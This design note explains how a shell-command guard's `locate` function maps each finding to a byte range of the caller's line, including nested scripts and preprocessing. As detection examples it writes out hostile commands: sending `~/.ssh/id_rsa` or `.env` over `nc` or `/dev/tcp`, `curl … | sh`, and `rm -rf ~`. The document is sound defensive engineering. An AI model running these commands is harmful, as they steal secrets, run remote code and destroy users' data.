# Where a finding is

Part of [the shell guard's design](../shell.md).

`locate` says where in the line each finding of `judge` is.
This page covers how it reads the line once for both answers, and where a finding's place comes from.
It also covers what a range covers, nested code, the line as the caller passed it, and what it costs.

Contents:

- [One reading, two answers](#one-reading-two-answers)
- [A finding's place is what its rule judged](#a-findings-place-is-what-its-rule-judged)
- [What a range covers](#what-a-range-covers)
- [Nested code](#nested-code)
- [The line as the caller passed it](#the-line-as-the-caller-passed-it)
- [What it costs](#what-it-costs)

```rust
locate(line, shell, &paths) -> Vec<Located>
```

A finding says what is risky.
Its `target` is the argument it is about, as written.
A caller that underlines that part of the line cannot search the line for the target:

- it may be there twice (`echo "~" && bash -c 'rm -rf ~'`);
- it may be written with quotes or escapes the target has lost (`rm -rf ~/x\ y` is about `~/x y`).

`locate` says where each finding is.
Each place is the byte range of the line, as the caller passed it, that the finding is about.
It also says what that range covers.

`Finding` stays core's type, shared by every guard, and built by hand by some callers.
So the range is not one of its fields.
`Located` pairs a finding with its `range` and a `covers`.
The `covers` is `Covers::Target`, `Covers::Part` or `Covers::Line`.

Both types are the shell guard's own, and marked `#[non_exhaustive]`.
So a finer kind of range, or a field, can come later.
The name says the question it answers, as `judge`, `effect` and `explain` do.
`Span` stays the secrets guard's word for a rule and a range with no text.

```rust
use milo_guards_shell::{locate, Covers, Paths, Shell};

let line = r#"echo "~" && bash -c 'rm -rf ~'"#;
let found = locate(line, Shell::Posix, &paths);
assert_eq!(found[0].covers, Covers::Target);
assert_eq!(&line[found[0].range.clone()], "~"); // the one `rm` is given, at 28
```

## One reading, two answers

`locate` gives the findings of `judge`, in the same order.
Both take them from one reading of the line (`JudgedLine`).
`locate` asks it to keep, beside what it reads, where each part of the line is.

Nothing the rules read depends on that:

- what is kept is in fields no rule looks at;
- a unit's place and words take no part in comparing two units.

So the split, and every finding, is the same either way.

`judge` keeps none of it.
Every hook returns at once, and nothing is made for the ranges.

The `misplaced` of `tests/common` holds the two to the same findings.
It does so for every case of every case file, every row of the tables, and the random lines.

## A finding's place is what its rule judged

A range is never found by searching for a word that reads as the target.
Two words that read the same cannot be told apart by what they read as.
Examples are `grep "~/.ssh/id_rsa" ~/.ssh/id_rsa`, `kill -s 0 -s KILL 0` and `cp ~/.bashrc a ~/.bashrc`.
A finding's place comes from what made it.

### The word the rule judged

**The word the rule judged.**
The walk keeps each word it reads for a program, an argument or a redirect's file.
It keeps where the word is in the line, and what the guard read it as.
Each unit keeps the words of its program and arguments, in step with them.

A rule passes on the argument it judges by reference.
So `detect` tells which argument a finding is about by where it is in memory.
It may be an argument or the program of a unit.
It may be a redirect's file: a write, a read, or a file redirected onto units.

A rule may judge an argument by what it expands to: `{/etc,/usr}`, a pattern, or a variable's values.
Then it says so while it does.
A finding about one of those values is about the argument, whose word holds it.

The send rule names the argument it traced a secret from.
It is told while that argument is there to be told.
A copy made to judge a unit from another folder names none.

Taking a wrapper off keeps the words of what is left.
Any other change to the arguments leaves them out of step.
Or the argument no longer reads as its word.
Then the word is not taken.

### Otherwise, the part it was found in

**Otherwise, the part it was found in.**
The part is one of these:

- the command: a pipeline's stage, with the redirects of its statement, and of a list, a group or a loop it is in;
- the word that holds the nested code;
- the line.

## What a range covers

Every range is inside the line, and on its character boundaries.
So `&line[range]` never panics.
It is empty only when the line is.

### `Covers::Target`

**`Covers::Target`** is the word the rule judged, as the line writes it, when that word is the target.
The word may be an operand, a flag, a program, or a redirect's file.
So `> ~/.bashrc` covers `~/.bashrc`, not the operator.

The word keeps its quotes, escapes, tilde, braces, variable or `(D)`:

- `rm -rf "$HOME"` covers `"$HOME"`, quotes included, though the target is `~`, which the guard reads it as;
- `rm -rf ~/x\ y` covers `~/x\ y`;
- `rm -rf $D` after `D=~` covers `$D`.

The guard, reading that word as it reads one word, reads it as the target.

A part of the line the guard passed on as the target, by where it is in the text it read, is one too.
An example is `>out rm -rf ~` after a group.
That holds when each of its bytes is the line's.
One the guard spelled again is the command (`Invoke-Command<U+00A0>$b`, a curly quote).

A dynamic word reads as its source text.
So it is the target only when each byte of it is the line's.
So ``kill `pgrep\<newline> node` `` is the command.

Nothing of a text its grammar could not read in full is a target.
Nor is anything of a text such a text passes on.

### `Covers::Part`

**`Covers::Part`** is a part of the line that holds what the finding is about.
It is used where no word of it is known to be what the rule judged.
It is one of these:

- The command. The command is for a finding with no target, such as `git push --force`. It is also for a target the rule made rather than read. Examples are `bzip2 ~/.bashrc` writing `~/.bashrc.bz2`, the value of `--extract-t=/etc`, a wrapper's name, and what a search finds.
- The word the rule judged, when the target is one of the values it expands to, and not the word itself.
- The commands that read and send a secret together. For `cat ~/.ssh/id_rsa | nc host 1`, that is the pipeline.
- The word or region that holds nested code whose text is not the line's bytes one for one (below).

A finding with no target, and one whose target has no word of its own, are both `Part`.

### `Covers::Line`

**`Covers::Line`** is the whole line, for a finding about no one part of it:

- the line is too long;
- it takes too long to read;
- it cannot be read in full;
- it opens what it never closes;
- what the flow of a secret through the line comes to (`writes a secret into files too many times to follow`).

### Pipelines and repeated findings

A finding about a pipeline covers the stage that does it.
So `curl … | sh` is the `sh`, which runs what it reads.
A secret one stage reads and another sends covers both.

A secret sent through a redirect covers the redirect's file, whatever an earlier word reads as.
An example is `echo .env | https PUT x.example/up < .env`.

A write and a later run of the file (`echo … > a.sh; sh a.sh`) is the run's operand.

Two findings the same are one, at the first place.
A rule may judge a word it reads conservatively.
For example, the send rule reads `: .env` as printing `.env`, so `: .env && cat .env > /dev/tcp/host/1` sends it.
There the first word it judged is the place.

## Nested code

A finding of a script the line runs, or of code it gives an interpreter, points into the outer line's bytes that hold it.

A nested text is placed byte for byte only where it is the line's own bytes, one for one.
Where it is not, it is placed as a whole, at the word or the part that holds it.
Placing it so gives a wider range that is right, never a narrower one that may be wrong.

Where it comes from is known, not searched for.
It is the first of these:

1. A part of the text being read, by where it is in memory (cmd's `set X=1 && …`).
2. The launcher that made it of the unit's arguments. The launcher says which by where they are in memory, never by what they read as. It is one argument, and where in its value the script starts. The place is the whole value, what follows `--eval=` or `-c`, or, for an alias, where in the word the value is. Or it is a run of arguments joined by a space (`eval`).
3. Else, the part being read: the command.

Some launchers cut their script out of an option's value without saying where.
Examples are `tar --checkpoint-action=exec=…`, `rsync --rsh=…`, `strace -o '|…'` and `npm exec -c=…`.
They place it at the command.
So an argument that reads the same as the script is never taken for it (`tar -cf x.tar --to-command='rm -rf ~' 'rm -rf ~'`).

| How the code is nested | What its findings cover |
| --- | --- |
| A word in single quotes, or in double quotes with no escape or expansion in it (`bash -c 'rm -rf ~'`, `sh -c 'bash -c "rm -rf /etc"'`, `powershell -Command "…"`) | byte for byte: the inner word (`~`) |
| A word with escapes or expansions (`bash -c "echo \"hi\"; rm -rf ~"`, `$'…'`) | the outer word, never a word of the command that runs it that reads the same (`bash -c "…" ~`) |
| The words of `eval`, `yarn exec` and the like, joined | each word placed as a whole: the outer word that holds the inner target (`'~'` in `eval rm -rf '~'`); one word joined to none is that word's value (`eval 'rm -rf ~'`: byte for byte) |
| An alias's value written as one word (`alias 'x=rm -rf ~'`) | byte for byte; with quotes in the middle of the word (`alias x='rm -rf ~'`), the word |
| A here-document's body (`sh <<EOF`, `python3 - <<'PY'`) | the command and its here-document |
| What cmd passes on as it is (`cmd /c …`), a `-ArgumentList`, an encoded script (`-EncodedCommand`, which is not read), an archiver's commands, a command a tracer pipes its output to, a script cut out of an option's value, a database client's shell escape (`psql`'s `\!`), code a value holds that runs later | the part that runs it |
| cmd's part read again on its own (`set X=1 && del y`, `ver && if …`): as written | byte for byte; with carets taken off (`ca^ll rd …`) or a `'VBS` marker escaped, the statement |
| A PowerShell script block (`{ … }`) | byte for byte: it is part of the line's own tree |
| Inline Python and JavaScript | the word that holds the code (`-c'…'` and `--eval='…'` included), always: the reader gives acts, not places, and a string of the code that reads the same as the target may not be where the code got it (`shutil.rmtree('/home' + '/me'); print('/home/me')`); a script the code hands a shell is placed at the code's word too |
| An alias or a function used later | where it is read: a POSIX function's body and an alias's value where they are written; a use of an alias with words of its own (`alias x='rm -rf'; x ~`) and a PowerShell alias where it is used |

## The line as the caller passed it

The guard prepares a line before its grammar reads it.
Every range is in the line as given, not in what the grammar read.

Each step keeps where it put each byte, in a `Map` of pieces:

- a run that is the same bytes, placed byte for byte;
- a run the guard spelled again, a character for a character, or a quote put in. Its ends stay where they are;
- a text placed as a whole at the part that holds it, where no end is precise.

The steps are these:

- POSIX: each backslash-newline is taken out (`r\<newline>m` is `rm`), in a here-document's body too. zsh's `(D)` glob qualifier is taken out too, and stays in its word's range.
- PowerShell: a space, quote or dash read as an ASCII one is written as that one. In `Remove-Item<U+00A0>C:\Windows`, the two bytes of the space are one, and the path after it is placed at its own bytes. A number's letters are written in lower case. A word that is a variable and a path is put in quotes, which land on no byte of the line.
- cmd: a line break is put at the end, which lands on none either.

What a step leaves is checked to be the same bytes before and after it.
Edits that do not hold place the text as a whole, never by guess.
A word of a text its grammar could not read in full is never taken for the word as written.
A tab, a carriage return, and white space before the line are bytes like any other.
So is a multi-byte character before, inside or after a word.

`explain` gives no ranges.
Its arguments are what the rules saw, after the wrappers came off and words were read again.
So many have no word of their own.
And it would make `explain` keep what `locate` keeps, though its time is held on the longest lines.
Keeping more is a second change, left for when a caller asks.

## What it costs

`judge`, `effect` and `explain` keep nothing of this.
The walk's hooks return at once when no range is asked for.
The guard builds none of the edits, words or identities.
cmd's words are compared after a program splits them again only when they are kept.

`locate` keeps these:

- a word for each word it reads;
- a place for each unit, redirect and finding;
- a map for each text;
- the address of each argument of the split.

Each is bounded by the text the grammars parse, which the line's budgets bound.
What it does besides is counted, each loop of it:

- A launcher names the script's arguments by address. So placing a script costs its own bytes, compared once with the word's value, and the words it was joined from. No unit is copied, and no argument looked over.
- A slice of a text, an edit of its map, and a range located in it look only at the pieces they span. They are found by halving, and each is counted.
- A redirect a run of units holds is noted once, the run and the part (`{ a; b; } >f >g` once). It is not laid over each unit as it is read.

For the last: one sweep over the units, when the line is placed, gives each the redirects it holds.
So a unit inside many groups costs the units and the redirects, not their product.
So does a group of thousands of commands with thousands of redirects.
Laid over each unit for each redirect, `{ a; … }` with 10,000 commands and 10,000 redirects took 22 times what `judge` takes.

The `__testing` feature counts that work (`testing::ranges`).
`tests/robust/` holds it within 16 steps a byte of the text parsed, plus 4,096.
It does so for these lines:

- the lines it holds to their counts;
- a command that runs thousands of scripts, with thousands of arguments besides;
- `eval` of thousands of words;
- groups of thousands of commands and redirects, flat and nested.
